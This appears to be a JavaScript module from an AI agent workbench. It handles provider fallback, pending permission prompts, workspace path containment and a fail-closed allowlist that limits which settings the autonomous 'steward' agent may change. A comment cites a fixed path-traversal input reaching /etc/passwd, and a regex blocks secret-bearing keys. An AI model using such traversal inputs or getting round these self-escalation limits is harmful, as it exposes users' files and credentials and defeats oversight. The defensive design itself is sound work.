//   ① 管家自己在用的端点(stewardProviderId)> ② 全局主端点(activeProvider,是 OpenAI 端点时)>
//   ③ 用户上次用的(lastUsedEngineRoute,是 OpenAI 路由且端点还在)> ④ 端点清单里第一个能对话的。
// 「能对话」= 不是 claude-cli、不是 toolbox- 自动接入的、且不是只做语音的(models 全带 asr 标记)。一个都没有 → null,
// 调用方留全局缺省并记审计(不拒绝开线程:没端点不该把事儿卡死,但要留痕)。纯函数、不构造 engineRoute(同上一函数的理由)。
function stewardChatCapableProvider(p) {
  if (!p || typeof p !== 'object') return false;
  const id = String(p.id || '');
  if (!id || id === 'claude-cli' || id.startsWith('toolbox-')) return false;
  const models = Array.isArray(p.models) ? p.models : [];
  const nonChatOnly = models.length > 0 && models.every(m => m && typeof m === 'object' && Array.isArray(m.caps) && m.caps.some(cap => cap === 'asr' || cap === 'asr-stream' || cap === 'embedding'));
  return !nonChatOnly;
}
// A service can offer speech, embeddings and dialogue. Apply the same
// rule to its saved default and to explicit selections. Unlisted custom chat
// models remain usable when the provider supplied no capability information.
function stewardChatModelAllowed(provider, selected) {
  if (!stewardChatCapableProvider(provider) || provider.enabled === false) return false;
  const models = Array.isArray(provider.models) ? provider.models : [];
  const id = String(selected || '').trim() || provider.model || models[0]?.id;
  const caps = models.find(row => row?.id === id)?.caps;
  return !Array.isArray(caps) || !caps.some(cap => cap === 'asr' || cap === 'asr-stream' || cap === 'embedding');
}
function stewardOpenAiFallback(config) {
  const cfg = (config && typeof config === 'object') ? config : {};
  const providers = Array.isArray(cfg.providers) ? cfg.providers : [];
  const byId = (id, model) => providers.find(p => p && p.id === id && stewardChatModelAllowed(p, model)) || null;
  const pick = (p, model, source) => ({ providerId: String(p.id), model: String(model || '').trim() || String(p.model || ''), source });
  // 局部名带 fb 前缀:103b 的依赖扫描按标识符认模块间引用,裸的 main/last/first 会被当成读了 14-main 的顶层符号。
  const fbOwn = byId(String(cfg.stewardProviderId || '').trim(), cfg.stewardModel);
  if (fbOwn) return pick(fbOwn, cfg.stewardModel, 'steward');
  const fbGlobal = byId(String(cfg.activeProvider || '').trim());
  if (fbGlobal) return pick(fbGlobal, '', 'global');
  const fbRoute = (cfg.lastUsedEngineRoute && typeof cfg.lastUsedEngineRoute === 'object') ? cfg.lastUsedEngineRoute : null;
  const fbLast = fbRoute && fbRoute.engine === 'openai' ? byId(String(fbRoute.providerId || '').trim(), fbRoute.model) : null;
  if (fbLast) return pick(fbLast, fbRoute.model, 'last');
  const fbFirst = providers.find(item => stewardChatModelAllowed(item)) || null;
  if (fbFirst) return pick(fbFirst, '', 'first');
  return null;
}

// ③ 「它在问你」(§11.9 D4)。三态,判定顺序固定:
//   正式待决 question > 活回合(在跑就不算在问你)> 软问句(最后一条助手消息以问号收尾)。
// question 是【机器可答】的(有 questionId,前端给选项按钮);soft 只是一句话,答它走递话通道。
const STEWARD_ASKS_YOU_CHARS = 300;
function stewardAsksYou(input) {
  const o = (input && typeof input === 'object') ? input : {};
  const q = (o.question && typeof o.question === 'object') ? o.question : null;
  if (q && q.questionId) {
    return { kind: 'question', text: stewardSanitizeText(q.text || '').slice(0, STEWARD_ASKS_YOU_CHARS), questionId: String(q.questionId) };
  }
  if (o.activeTurn === true) return null;
  const said = String(o.lastAssistantText == null ? '' : o.lastAssistantText).trim();
  // 半角 '?' 与全角 '\uff1f' 都算(同上一条理由,全角写转义)。
  if (!/[?\uff1f]$/.test(said)) return null;
  // 最后一段:按换行或句末标点切,取末尾那一截(≤300 字)。整段没有分隔时就是它自己。
  const tail = said.split(/\n+/).pop().split(/(?<=[\u3002!\uff01;\uff1b])/).pop().trim() || said;
  return { kind: 'soft', text: stewardSanitizeText(tail).slice(0, STEWARD_ASKS_YOU_CHARS) };
}

// ⑤ 线程行/线程详情的 asksYou:把【待决行】抽成 stewardAsksYou 要的 question 形状。
// 两个调用面(13g 的 steward_thread_status、13e 的看板行叠加层)各自抽一遍的话,
// 「问题原文取哪个字段」就会漂成两套。
// 117m-A2(用户第六轮走查⑤⑥「系统提示的需要我通知,在管家界面也点不开」/「需要我允许的也没在线程中」):
// 修前这一行只认 `iv.type === 'question'`,于是【四类待决】(§3.1 的 permission/question/plan/pool,
// 与 13i-steward-inbox 的 intervention 表同一口径)里只有一类能变成「它在问你」。真机
// sess_8bb0dd55d35045b0 的 14 条待决全是 permission(最后一条 02:34:57 请求、02:36:57 decidedBy
// 'timeout' 被拒),于是:看板行拿不到 asksYou -> 没有 pill;抽屉的问答卡整段不出 -> 右上说「需要你 1」
// 却什么都点不开。
// 修法:按【固定优先级】取第一条待决 question > permission > plan > pool;人话一律走下面那个单点
// stewardPendingOneLine(它对四类都已经有一句人话),本层不另写第二套措辞。
// 返回形状【只加不改】:question 一支逐字不变(既有断言看着 kind/questionId/text),只补一个与
// questionId 同值的 interventionId,让前端四类走同一个字段名去做决策。
function stewardAsksYouForThread(input) {
  const o = (input && typeof input === 'object') ? input : {};
  const list = Array.isArray(o.pending) ? o.pending : [];
  // 顺序即优先级:能【机器可答】的排前面(question 有候选项),再是「按一下就放行」的 permission,
  // 最后是两类「批准/驳回」。同一条线程同时挂多类时只报最靠前的那一条 —— 界面一次只让人做一件事。
  let pending = null;
  for (const type of ['question', 'permission', 'plan', 'pool']) {
    pending = list.find(iv => iv && iv.type === type) || null;
    if (pending) break;
  }
  if (pending && pending.choose === 'model') return { kind: 'model', text: stewardClipSay(pending.questionSummary), interventionId: String(pending.id || '') };   // 13bw: nothing to answer, a model is to be chosen
  if (pending && pending.type !== 'question') {
    // 活回合【不】压过正式待决:待决是「机器已经停在那儿等你按一下」,回合在不在跑都不改变这个事实
    // (question 一支的既有语义同此 —— stewardAsksYou 里 question 也判在 activeTurn 之前)。
    return {
      kind: String(pending.type),
      text: stewardSanitizeText(stewardPendingOneLine(pending)).slice(0, STEWARD_ASKS_YOU_CHARS),
      interventionId: String(pending.id || ''),
      // permission 一支多带三样,抽屉要用它们说「这一步要动什么、能不能撤回」(registerIntervention
      // 落盘时就有,不是这里现编的)。
      ...(pending.type === 'permission' ? {
        toolName: String(pending.toolName || ''),
        target: stewardPermissionTarget(pending),   // 第三波 M4：前端按语言拼「等你放行：写入文件「x」」，不再印服务端中文整句
        tier: String(pending.tier || ''),
        revertible: pending.revertible === true,
      } : {}),
    };
  }
  const first = pending ? (Array.isArray(pending.questions) ? pending.questions : [])[0] : null;
  const asks = stewardAsksYou({
    question: pending ? { questionId: String(pending.id), text: (first && (first.question || first.title)) || pending.questionSummary || '' } : null,
    activeTurn: o.activeTurn === true,
    lastAssistantText: o.lastAssistantText,
  });
  return (asks && asks.kind === 'question') ? { ...asks, interventionId: asks.questionId } : asks;
}

// ── 待决与原话的两个纯文本格式化函数(117l 从 13g 搬来,零行为变化)────────────────
// 它们零 IO、零全局状态,本来就属于 06i 这一层;留在 13g 只是历史。搬家的直接理由是
// steward-runner.static ①的「13g < 2000 行」—— 那条规矩是 116f 立的(新判定往 13h/06i 放,
// 不往 13g 堆),本波不放宽它。调用方全在 13g,跨模块方向是 13g -> 06i(后向边,合法)。
const STEWARD_LAST_SAY_CHARS = STEWARD_DIGEST_LIMITS.lastSayChars;   // 200,与总览行同一口径
function stewardClipSay(value) {
  const raw = stewardSanitizeText(value, true);
  return raw.length > STEWARD_LAST_SAY_CHARS ? raw.slice(0, STEWARD_LAST_SAY_CHARS) + '…' : raw;
}
// 走查 #12:权限待决的一句人话(管家的「等你」行、抽屉、总览都读 stewardPendingOneLine 这一个来源)。
// 常用工具说清要对哪个文件做什么;认不出的工具才退回工具名 —— 总比「edit 级」这种档位黑话好懂。
const STEWARD_PERMISSION_VERBS = Object.freeze({
  file_write: '写入文件', file_edit: '修改文件', file_delete: '删除文件', file_move: '移动文件', file_copy: '复制文件',
  powershell_run: '运行一条命令', script_run: '运行一段脚本', http_download: '下载文件',
});
// 第三波 M4：权限待决要对哪个文件动手（只取文件名）。独立出来，让 asksYou 也能带上结构化的 target，前端按界面语言拼句。
function stewardPermissionTarget(iv) {
  const input = iv && iv.input && typeof iv.input === 'object' && !Array.isArray(iv.input) ? iv.input : {};
  const target = input.path || input.from || input.dest || '';
  return target ? stewardSanitizeText(String(target).replace(/[\\/]+$/, '').split(/[\\/]/).pop() || '') : '';   // 不借 00-boot 的 path(会多一条循环边)
}
function stewardPermissionPlain(iv) {
  const tool = String((iv && iv.toolName) || '');
  const name = stewardPermissionTarget(iv);
  const verb = STEWARD_PERMISSION_VERBS[tool];
  if (verb) return name ? `${verb}「${name}」` : verb;
  return name ? `用「${stewardSanitizeText(tool || '?')}」处理「${name}」` : `使用工具「${stewardSanitizeText(tool || '?')}」`;
}
function stewardPendingOneLine(iv) {
  const type = String((iv && iv.type) || '');
  if (type === 'permission') return '等你放行:' + stewardPermissionPlain(iv);   // 走查 #12:不再印「工具 file_write(edit 级)」
  if (type === 'question') {
    const first = (Array.isArray(iv && iv.questions) ? iv.questions : [])[0];
    return stewardClipSay((first && (first.question || first.title)) || iv.choose === 'model' && iv.questionSummary || '等待你回答');
  }
  if (type === 'plan') return stewardClipSay(iv.planSummary || '计划等待批准');
  if (type === 'pool') return stewardClipSay(iv.task || '任务池提案等待批准');
  if (type === 'replan') return stewardClipSay(iv.summary || '重规划提案等待批准');
  return stewardClipSay(type || '未知待决');
}

// ── 117y-S1(27 号文 §11.18.2):管家【正文】的天花板裁剪。────────────────────────────────
// **与上面的 stewardClipSay 不是一回事,两者永远不要合并**:
//   · stewardClipSay 喂的是【总览行与待决一行话】—— 那是列表里的一行摘要,200 字加省略号正是
//     对的做法,一行摘要本来就不该说完整;
//   · 这个函数喂的是管家在对话里说的【那段话本身】。它不是「让它少说」的手段(少说是提示词的事,
//     见 06b steward.rules 第 7 条与输出契约里的 ≤600 字目标),只是一道防病态载荷的天花板 ——
//     尤其 13o 那条 JSON 解析失败的兜底会把【整份原始模型输出】灌进来。
// 判据:天花板之前的【最后一个句末标点】处切(中文句号与全角叹号问号 + 三个半角同形字,共六个);
// 一个都找不到才退回裸切。切了就明说:末尾缀一句诚实的话,不许假装这就是它说完了(§11.18.2)。
// 表里第二、三个是【全角】叹号 U+FF01 与问号 U+FF1F,不是半角的 U+0021/U+003F(本刀写这行时
// 被静默归一成半角一次)。改这张表之后必须逐字节核码位:归一成半角的话表就只剩半角三个,
// 中文回复触顶时会全部退回裸切 —— 而那是肉眼看不出来的。
const STEWARD_SAY_SENTENCE_ENDS = Object.freeze(['。', '！', '？', '.', '!', '?']);
const STEWARD_SAY_TRIMMED_NOTE = '\n(话太长,先说到这里;后面还有,是工作台截断的,不是我说完了。)';
function stewardTrimSayAtSentence(value, ceiling) {
  const raw = String(value == null ? '' : value);
  const limit = Math.floor(Number(ceiling));
  if (!Number.isFinite(limit) || limit <= 0 || raw.length <= limit) return raw;
  const head = raw.slice(0, limit).replace(/[\uD800-\uDBFF]$/, '');
  let cut = -1;
  for (const mark of STEWARD_SAY_SENTENCE_ENDS) {
    const at = head.lastIndexOf(mark);
    if (at > cut) cut = at;
  }
  return (cut >= 0 ? head.slice(0, cut + 1) : head) + STEWARD_SAY_TRIMMED_NOTE;
}

// ── 管家记忆层(§4)。kind 白名单与容量硬上限;词项 Jaccard 用于同义去重(113a 向量化落地前的口径)。
const STEWARD_MEMORY_KINDS = Object.freeze(['profile', 'preference', 'habit', 'focus', 'policy']);

// quoteMin/quoteChars:steward_memory_write 的 sourceRef.quote(来源原话片段)的下限与上限 —— 下限防「的 / 是」这种到处能命中的碎片,
// 但用户整条消息本身比下限还短时,整条消息就是合法的引文(见 13l stewardQuoteInSource)。
const STEWARD_MEMORY_LIMITS = Object.freeze({ textChars: 300, maxEntries: 200, dedupeJaccard: 0.8, searchLimit: 50, quoteMin: 6, quoteChars: 200 });
// 129b:三张只读清单(技能 / 端点与模型 / playbook)的行数与描述预算。一个数管三处 —— 它们是
// 同一类东西(「有哪些可选」的目录),没有理由各有各的上限。40 行按今天的真实规模定:技能四源
// 合起来几十条、端点个位数、playbook 十几条,够列全;真超了模型可以带 q 再问一次。
// 落在 06i 而不是 13m:13m 排在 13l【之后】,13l 的实现引用它会造前向边(§11.3 不得新增)。
const STEWARD_CATALOG_ROWS = 40;
const STEWARD_CATALOG_DESC_CHARS = 120;

// ── 129d「眼睛」四件的纯判据(31 号文 §2.2)──────────────────────────────────────────────
// 单次取回的字符上限。与深读的单次上限同量级 —— 「管家一次能吞多少」不该因为来源是网页
// 还是线程而有两个数。总量另受 stewardReadBudgetChars 管(那是一趟到访的总预算)。
const STEWARD_EYES_CHARS = 12000;
// ── 129f「嘴」(31 号文 §2.4「叫得到你」):管家主动叫人 ──────────────────────────────────────
// 只在这三类事上叫(原文口径):等你拿主意 / 出错了 / 收工了。**不许扩到别的类** —— 能叫人的
// 理由一多,通知就变成噪音,用户第一件事就是把它整个关掉,那时真要紧的那条也叫不到他。
const STEWARD_NOTIFY_KINDS = Object.freeze(['needs_you', 'failed', 'done']);
const STEWARD_NOTIFY_TEXT_CHARS = 120;          // 一条通知的正文上限(系统通知本来也印不下更多)
const STEWARD_NOTIFY_WINDOW_MS = 60 * 60 * 1000; // 熔断窗口:滚动一小时
// ── 129g 代答的依据(31 号文 §2.5「答案在记忆或委托书里有依据时才代答」)────────────────────
// 为什么有这一族常量:代答是管家唯一一个【替用户说话】的动作 —— 递话时那句话是用户的原话,
// 代答时那句话是管家自己编的,而线程分不出来(两者走同一条 decideIntervention)。所以依据必须是
// **机械可核**的,不能是模型自己说「我有依据」。两种依据各有各的核法:
//   · 记忆:给条目 id,服务端回库里查 —— 必须真的存在、仍是 active、没过期。伪造的 id 当场穿帮。
//   · 委托书:给**原文片段**,服务端按 indexOf 逐字核对 —— 不做相似度。J12 那一轮已经用实测
//     证伪过「中段相似度能分辨改述与反话」(改述 0.176 < 反话 0.556),这里不再走回同一条路。
// 引号片段的下限 8 个字符:短于这个的片段(「是」「均价」)在任何一份委托书里都能碰巧命中,
// 那样的「依据」等于没有依据。上限 200 只是别让它把决策账本撑爆。
// shownChars:代答被驳回、降级成按钮时,确认面板那两行(「它问你:…」「我要替你答:…」)的裁剪长度。
// **有意比 13m 的 STEWARD_ACT_CONFIRM_VALUE_CHARS(40)宽得多**:那个数是给配置项的值用的
// (键=值,40 字够看);而这里第二行就是用户要拍板的【那句答案本身】,截在 40 字等于让他批一段
// 自己没看全的话 —— 那正是这一刀要治的毛病。
// 住在 06i 而不是 13m(确认面板那族常量的老家)是因为**依赖方向**:13k 要用它,而 13m 排在 13k
// 之后 —— 直引就是一条新的前向边(实测当场把 68 顶成 69)。06i 对两边都是后向边。
const STEWARD_ANSWER_BASIS = Object.freeze({ quoteMin: 8, quoteChars: 200, maxMemoryIds: 4, shownChars: 200 });
// 路径同一性:Windows 不分大小写、分隔符两种写法都有。判据单点在这里,四处消费不许各写一遍。
function stewardSamePath(a, b) {
  const norm = v => String(v == null ? '' : v).replace(/[\\/]+/g, '/').replace(/\/+$/, '').toLowerCase();
  const x = norm(a), y = norm(b);
  return Boolean(x) && x === y;
}
// 这个路径落在哪个【已登记工作区】里?返回那个根;不在任何一个里返回空串(fail-closed)。
// 判据只认 config.workspaces —— **recentWorkspaces 不算**(打开过 ≠ 授权过,31 号文红线 2 的原话)。
// W7:「已登记」= 用户的常用工作区 ∪ 如意自己为任务开的文件夹(config.stewardManagedWorkspaces)。
// 后者从这一刀起不再追加进 workspaces[](那张表就是界面上的常用工作区),但它们仍是工作台自己建、
// 自己登记过的目录 —— 管家照样能读里面的交付(steward_file_read)、能把线程挪进去(thread_workspace)。
// opts.requireRead:只认【没关掉读权限】的那几行(设置里工作区的「读」开关 read:false)。steward_file_read 用 —— 3.0 收口走查(第四波):
// 修前这里不看 read,管家能读用户明确关掉读权限的工作区里的任意文本文件。stewardManagedWorkspaces 没有 read 字段,照旧认。
function stewardWorkspaceRootFor(rawPath, config, opts) {
  const requireRead = Boolean(opts && opts.requireRead);
  const norm = v => String(v == null ? '' : v).replace(/[\\/]+/g, '/').replace(/\/+$/, '').toLowerCase();
  // 先把 `.` / `..` 段词法消掉再比前缀:修前 `<ws>/../../etc/passwd` 以 `<ws>/` 开头就算「在工作区里」,
  // steward_file_read 读到了工作区外的文件、steward_thread_workspace 把线程目录设成了 /etc。
  // 退到根之上(`..` 比段数多)的一律不认。符号链接/联接的真实落点由调用方按 realpath 再判一道。
  const lexical = v => {
    const s = norm(v);
    const lead = s.startsWith('/') ? '/' : '';
    const out = [];
    for (const seg of s.split('/')) {
      if (!seg || seg === '.') continue;
      if (seg === '..') { if (!out.length) return ''; out.pop(); continue; }
      out.push(seg);
    }
    return out.length ? lead + out.join('/') : '';
  };
  const target = lexical(rawPath);
  if (!target) return '';
  const rows = [
    ...(Array.isArray(config && config.workspaces) ? config.workspaces : []),
    ...(Array.isArray(config && config.stewardManagedWorkspaces) ? config.stewardManagedWorkspaces : []),
  ];
  for (const row of rows) {
    if (requireRead && row && row.read === false) continue;
    const root = String((row && row.path) || '');
    const key = norm(root);
    // 「在这个根里」= 恰好是它,或以它加一个分隔符开头。少了那个分隔符,`C:/work` 会把
    // `C:/work-secrets` 也算进来 —— 这是路径前缀判据的经典错法。
    if (key && (target === key || target.startsWith(key + '/'))) return root;
  }
  return '';
}
// ── W7:工作区的【名字】与【出身】(两个纯函数,管家清单 / cwd 校验 / 事项读模型三处共用)────────────
// 名字:给管家看、也收管家回填的那个短名。默认取末段名;两个工作区末段名撞了(大小写不计)就往上多带
// 一段(`客户A/报告` 与 `客户B/报告`),还撞就再多带,直到分开或用完整路径。全路径不进管家上下文
// (117w-W1 ③ 的纪律:它是围栏信息),而末段名撞车时模型分不清 —— 修前两处都是只给末段名、回填又
// 只收绝对路径,于是模型【根本填不对】任何一个 cwd,只能省掉、让工作台再开一个新文件夹。
// 入参是路径数组,返回同长度的名字数组(顺序对齐)。纯字符串运算,不碰文件系统。
function stewardWorkspaceLabels(stewardLabelPaths) {
  const list = Array.isArray(stewardLabelPaths) ? stewardLabelPaths.map(p => String(p == null ? '' : p)) : [];
  const segs = list.map(p => p.replace(/[\\/]+/g, '/').replace(/\/+$/, '').split('/').filter(Boolean));
  const depth = list.map(() => 1);
  const labelOf = i => (segs[i].length ? segs[i].slice(-depth[i]).join('/') : list[i]) || list[i];
  for (let round = 0; round < 64; round++) {
    const groups = new Map();
    list.forEach((_, i) => { const k = labelOf(i).toLowerCase(); if (!groups.has(k)) groups.set(k, []); groups.get(k).push(i); });
    let grew = false;
    for (const members of groups.values()) {
      if (members.length < 2) continue;
      for (const i of members) if (depth[i] < segs[i].length) { depth[i] += 1; grew = true; }
    }
    if (!grew) break;
  }
  return list.map((_, i) => labelOf(i));
}
// 出身:这个目录是不是【如意自己的】—— 落在数据根里(管家会话自己的 cwd、子代理 worktree、上传与临时
// 目录全在那儿),或者是如意为任务开的、用户还没收编(adopted)的那种。用户亲手加进常用的一律不算。
// dataRootPath 由调用方给(06i 不引用任何外部符号)。
// aliases:数据根的其它写法(00 dataRootAliases —— 迁移后旧位置上的联接)。改名前落盘的线程 cwd 写的是旧前缀。
function stewardRuyiOwnedPath(rawPath, config, dataRootPath, aliases = []) {
  const norm = v => String(v == null ? '' : v).replace(/[\\/]+/g, '/').replace(/\/+$/, '').toLowerCase();
  const target = norm(rawPath);
  if (!target) return false;
  for (const base of [dataRootPath, ...(Array.isArray(aliases) ? aliases : [])]) {
    const root = norm(base);
    if (root && (target === root || target.startsWith(root + '/'))) return true;
  }
  const rows = Array.isArray(config && config.stewardManagedWorkspaces) ? config.stewardManagedWorkspaces : [];
  return rows.some(row => row && row.adopted !== true && norm(row.path) === target);
}
// 有验收账本的线程:它【自己在交付里列出来的】文件清单(02 的 mission.result.artifacts,封顶 50 条)。没有账本的走 13aa stewardProducedFiles。
// 不是「它 cwd 里的任何文件」—— 那等于把线程的工作目录整个开给管家看。
function stewardThreadArtifactFiles(head) {
  const rows = (head && head.mission && head.mission.result && Array.isArray(head.mission.result.artifacts))
    ? head.mission.result.artifacts : [];
  return rows.map(a => String((a && a.path) || '')).filter(Boolean).slice(0, 50);
}
// 分词:拉丁按词切,中日韩按 2-gram 切(与 07-autonomy 的 tokenizeToolSearchText 同一思路,但这里必须
// 自足 —— 06i 不引用任何外部符号)。
function stewardMemoryTerms(value) {
  const normalized = String(value == null ? '' : value).normalize('NFKC').toLowerCase();
  const out = new Set();
  for (const word of normalized.split(/[^\p{L}\p{N}]+/u)) {
    if (!word) continue;
    if (/[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}]/u.test(word)) continue; // CJK 走下面的 2-gram
    if (word.length > 1 || /^\d+$/.test(word)) out.add(word);
  }
  for (const segment of normalized.match(/[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}]+/gu) || []) {
    if (segment.length === 1) { out.add(segment); continue; }
    for (let i = 0; i + 2 <= segment.length; i++) out.add(segment.slice(i, i + 2));
  }
  return out;
}
function stewardTermJaccard(a, b) {
  const setA = a instanceof Set ? a : stewardMemoryTerms(a);
  const setB = b instanceof Set ? b : stewardMemoryTerms(b);
  if (!setA.size || !setB.size) return 0;
  let inter = 0;
  for (const term of setA) if (setB.has(term)) inter += 1;
  const union = setA.size + setB.size - inter;
  return union > 0 ? inter / union : 0;
}

// ─────────────────────────────────────────────────────────────────────────────
// 第 116 波 116-2e(27 号文 §3.5「如意设置」行):`steward_config_get` / `steward_config_set` 的
// 三级分级。allowlist 语义、fail-closed —— 没有明确列进 free/confirm 的键一律 forbidden。
//
// 为什么是白名单而不是黑名单:黑名单的失败方向是「新加的配置键默认可写」。管家是常在用户不在场时
// 自主运行的角色,它的设置面必须让【新增键默认最保守】。于是:
//   free      —— 管家可以直接改(改错了用户一眼看得见、一键改回:语言、输出风格、主题、专家界面开关、
//                 管家自己的节流与预算参数);
//   confirm   —— 必须用户【亲手按下】才生效(ctx.userPressed === true):换主端点/模型、子代理端点、
//                 MCP 连接器与浏览器目标、新线程默认权限、管家开关与「管家可以自己做的事」清单;
//   forbidden —— 任何权限都不经管家改:密钥/token、数据根与工作目录围栏、命令与桌面工具放行、
//                 授权书与提示词注入面。§3.3 永久豁免第 2 条「管家不得自我扩权」的配置侧落地。
//
// 兜底正则在【最前】判:哪怕将来有人把某个含 apiKey/token/secret/password 的键错列进 free/confirm,
// 它仍然是 forbidden(两道闸,不是一道)。
const STEWARD_CONFIG_SECRET_PATTERN = /apiKey|token|secret|password/i;

// free:改错了代价 = 用户看一眼就发现、一键改回;不影响钱、不影响权限、不影响能动世界的范围。
// 132b(53 号文 §2;用户 2026-09-21「希望能尽量改如意更多的选项」):从「新增键默认最保守、只登记 40 个」改成
// 逐键判过的三张表 —— 136 起 free 33 / confirm 96(此前 31/93;forbidden 数量随默认表总长浮动,以
// unit/steward-config-tier.test.js 的 EXPECTED 为准)。判据只有三条(§2.2):
//   free      改错了一眼看得见、一键改回,不花钱、不改权限、不扩大能动世界的范围;
//   confirm   会花钱、换执行主体、改「谁能不问就做什么」的边界,或影响用户多久看得见一件事 —— 用户按一下按钮;
//   forbidden 密钥、数据根与围栏、命令／桌面／工具放行、提示词注入面、自我扩权开关、簿记与用户行为记录。
// 兜底正则(apiKey|token|secret|password)仍在最前判:含 Tokens 的四个键(stewardContextBudgetTokens /
// summarySingleShotMaxTokensV1 / budgetGuardTurnTokensV1 / autoCompactMaxTokens)因此不进表 —— 不给正则开例外,代价是它们只能在设置页改。
const STEWARD_CONFIG_TIER_FREE = Object.freeze([
  'locale', 'outputStyle', 'theme', 'uiMode',
  // 管家自身设置(§3.5「管家自身设置除默认权限与自理清单外」)。stewardEnabledV1 与 stewardAutoActions 不在这里:
  // 前者是总开关、后者是「管家可以自己做的事」清单,两个都属于「管家扩自己的权」,一律 confirm。
  'stewardProviderId', 'stewardModel', 'stewardPollMs', 'stewardMaxTurnsPerHour',
  'stewardReadBudgetChars', 'stewardVisitIdleMinutes', 'stewardNotifyPerHour',
  'stewardConversationRetention', 'stewardMaxParallelThreads', 'stewardGlobalMaxTurnsPerHour',
  // 136:管家人设两键 —— 纯装饰(自称与口吻),改错了一眼看得见、一键清空,与 locale/theme 同类。
  'stewardPersonaName', 'stewardPersonaStyle',
  // 132b:等待时长 —— 变短只会更早拒／更早算卡住,变长只是多等,不放行任何东西(用户实报「线程提问的等待时长」改不了)。
  'permissionTimeoutMs', 'questionTimeoutMs', 'turnIdleTimeoutMs', 'autonomyPauseOnTimeout', 'autonomyPauseTtlMs',
  // 132b:显示粒度、启停整洁度、本地开销 —— 都是「看一眼就发现、一键改回」那一类。
  'dismissedMcpIds', 'monitorIncremental', 'includePartialMessages', 'storagePolicy', 'killOnDisconnect',
  'toolCatalogCacheTtlMs', 'sessionSearchIndexV1', 'runtimeFailureTelemetryV1',
]);

// confirm:改动会花钱、换执行主体、改变「谁能不问就做什么」的边界,或决定用户多久看得见一件事 —— 用户亲手按一下才算数。
const STEWARD_CONFIG_TIER_CONFIRM = Object.freeze([
  // 主端点与模型选择
  'agentCliType', 'useClaudeCode', 'engineMode', 'activeProvider', 'model', 'compactProviderId', 'compactModel', 'modelsApiBase',
  // 子代理端点(§3.5 逐字列出的 subagentPreferred*)
  'subagentPreferredProvider', 'subagentPreferredModel',
  // MCP 连接器启停与浏览器目标(§3.5:经 mcp_configure 同款审批)
  'externalMcpServers', 'enableMcpDropIn', 'includeWorkbenchMcp', 'browserAutomation',
  // 新线程默认权限、管家总开关与自理清单
  'permissionMode', 'stewardEnabledV1', 'stewardAutoActions',
  // 116-5a:线程自动摘要开关 —— 开着就在每一条新线程上花一次钱。
  'stewardThreadBriefV1',
  // 114a／130／131b:语音识别的三对键 —— 用户的声音／转写文字送去哪个端点、每句花钱。
  'asrProviderId', 'asrModel', 'asrStreamProviderId', 'asrStreamModel', 'asrFixMode', 'asrFixProviderId', 'asrFixModel',
  // 132b:引擎与上下文旋钮 —— 改的是「模型看得见什么、压缩怎么做、一回合多长」,直接影响花费与质量。
  'runtimeOptimizationShadowV1', 'runtimeToolRetrievalV1', 'runtimeObservationReducerV1', 'runtimeObservationRecallV1',
  'runtimeEvaporateBudgetBoundaryV1', 'runtimeHistoryReadDedupV1', 'runtimeSummaryPromptI18nV1', 'runtimeReseedTailUnitsV1',
  'runtimeReseedReattachFilesV1', 'runtimeCompactPrefixReuseV1', 'runtimeSessionNotesV1', 'runtimeSessionNotesInjectV1', 'runtimeSessionNotesMergeV1',
  'runtimeSummaryEntityCheckV1', 'runtimeEstimateBucketsV1', 'runtimeSummarySingleShotV1', 'summarySingleShotMaxOverridesV1',
  'runtimeSummaryFactTableV1', 'summaryFactTableMaxSamplesV1', 'runtimeSummaryRefineV1', 'runtimeBudgetGuardV1', 'budgetGuardWarnRatioV1',
  'runtimeToolTimeBudgetShadowV1', 'runtimeToolTimeBudgetV1', 'toolTimeBudgetWarnMsV1', 'toolTimeBudgetHardMsV1', 'toolByteBudgetShadowBytesV1',
  'runtimeVolatileTailLayoutV1', 'runtimeAppendOnlyToolSchemasV1', 'runtimeExecResultCacheV1', 'execResultCacheMaxEntriesV1',
  'runtimeMemoryVectorRecallV1', 'memoryAutoSemanticAdditionsV1', 'semanticRetrievalV1', 'coreMemoryMaxItemsV1', 'coreMemoryCharBudgetV1', 'memoryRelevanceMaxV1', 'memoryFixedSelectionMaxV1', 'memoryIndexCharCapV1',
  'toolEconomicsShadowV1', 'boundedReadSchedulerV1', 'boundedReadConcurrencyV1', 'metaToolHintsV1', 'actionArgumentModelViewV1', 'toolLoadingMode',
  'autoCompactThreshold', 'contextWindowOverrides', 'thinkingBudget', 'claudeThinkingEffort', 'betaInterleavedThinking', 'maxTurns', 'openaiMaxToolIterations',
  // 136:管家压缩触发线系数 —— 调高 = 管家每回合更贵,归「会花钱」那一类;管家只能递按钮。
  // 它的姊妹键 stewardContextBudgetTokens 撞密钥正则(Tokens)仍 forbidden,两个键有意不同档:
  // 正则不开例外(06i 头注),系数没撞正则,按判据落在 confirm。
  'stewardContextBudgetRatio',
  // 132b:并发与班组 —— 同时跑几个就是同时花几份钱。
  'subagentMaxConcurrent', 'subagentMaxPerTurn', 'agentWorkflowMaxNodes', 'agentNodeWrapUpMs', 'agentTaskPoolPolicy', 'agentTaskPoolAutoCap',
  'agentAutoModelTiering', 'shellSessionMax', 'agentAutoWake', 'agentSubWorkspacesV1', 'filesPastCommandsV1', 'folderNewsV1',
  // 132b:模型清单(改了它,下一条线程可能跑在另一个模型上)。
  'knownModels', 'extraModels', 'discoverModelsFromProxy',
  // 132b:调度器与安静卡 —— 123 波原本留在 forbidden(「让模型决定用户多久看见」);按用户新拍板改成 confirm:
  // 管家仍不能自己动,只能递按钮。schedulerEnabledV1 同理(它关掉 = 用户答应过的定时承诺一起停)。
  'schedulerEnabledV1', 'schedulerAskWaitMinutes', 'quietCardSnoozeMinutes',
  // 132b:管家自己的注意力面与执行主体 —— 117l D7／121-K3／123-N2 原本 forbidden;同上,改 confirm(用户按钮)。
  'threadIndexRecent', 'stewardThreadModels', 'modelEfforts', 'stewardFallbacksV1', 'newThreadEngine', 'newThreadRoute',
  'autoResumeClaudeSessions',
  // 170-11:有线程在跑时不让电脑自动睡 —— 费电,而且是这台电脑的事,由用户按。
  'keepComputerAwake',
]);

// confirm 里【只认亲手按】的几个:会注册任意命令、换出网地址或动管家自己的开关。其余 confirm 键,用户在这条消息里亲口要的就直接改
// (steward_config_set 的 userQuote,服务端逐字核对);2026-12-22 前,用户说了「改成 X」还要再按一次。
const STEWARD_CONFIG_PRESS_ONLY = Object.freeze(['externalMcpServers', 'enableMcpDropIn', 'includeWorkbenchMcp', 'browserAutomation', 'modelsApiBase',
  'stewardEnabledV1', 'stewardAutoActions', 'stewardFallbacksV1', 'permissionMode']);

